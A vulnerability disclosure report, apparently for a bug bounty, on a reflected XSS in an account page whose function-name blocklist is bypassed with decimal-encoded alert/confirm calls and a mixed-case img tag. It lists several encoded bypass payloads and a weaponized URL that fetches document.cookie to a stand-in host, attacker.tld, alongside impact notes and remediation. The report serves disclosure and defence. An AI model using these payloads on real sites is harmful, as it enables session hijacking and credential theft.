## Title
Unauthenticated Reflected XSS in Account Page Bypasses Function Filter via Decimal Encoding Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the account page at `https://account.pwnedbox.site/`. The server reflects user input into the HTTP response without context-aware output encoding. The filter blocks the literal `alert()` and `confirm()` function names, but decimal HTML character encoding `(&#97;lert(1), &#99;onfirm(1))` and mixed-case image tags `(<ImG srC=x onerror=...>)` bypass it, executing arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://account.pwnedbox.site/`

## Payload Used
```
cybrnoob'"<><ImG srC=x onerror=&#97;lert(1)>
```
## POC / Steps to Reproduce
1. Interact with the text box at `https://account.pwnedbox.site/` and observe whether the input `cybrnoob'"<>` is reflected in the source.
    <img width="960" height="540" alt="SCR-20261129-bxin" src="https://github.com/user-attachments/assets/c403b35c-ace5-44e7-b3b3-7edee94ebdf4" />
    <img width="960" height="540" alt="SCR-20261129-bxkz" src="https://github.com/user-attachments/assets/4a0b4dd7-a812-4aff-9878-44172ffb357f" />

2. Inject the javascript in the text box to see if it is executed.
   - Here it can be seen that the `alert()` and `confirm()` function is being filtered.
3. Verify whether filtering mechanism is case agnostic with a combination of encoded version of the tag.
    - For example:
      ```
      // Decimal-Encoded-Payloads
      &#99;onfirm(1)
      c&#111;nfirm(1)
      co&#110;firm(1)
      con&#102;irm(1)
      conf&#105;rm(1)
      confi&#114;m(1)
      confir&#109;(1)
      &#99;&#111;&#110;&#102;&#105;&#114;&#109;(1)
      
      // Decimal-Encoded-Payloads-Special-Characters
      confirm&#40;1&#41;
      ...
      ```
  - Note: `alert(), confirm(), prompt(), console.log(), console.error(), fetch()` all generate valid responses.
     - Here it can be seen that the injected payload executes seamlessly.
      <img width="960" height="540" alt="SCR-20261129-capd" src="https://github.com/user-attachments/assets/b85ddc5d-78af-4114-8e35-2313a837d53d" />
      <img width="960" height="540" alt="SCR-20261129-caqc" src="https://github.com/user-attachments/assets/b990fda4-78fc-4383-803a-09d3b26e424e" />
      <img width="960" height="540" alt="SCR-20261129-casq" src="https://github.com/user-attachments/assets/e6fc5d5d-3137-41e4-804a-7e02c7a3dd6d" />

4. Craft a weaponized URL (e.g., `https://account.pwnedbox.site/?q=<ImG srC=x onerror=&#102;etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat fname and lname as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
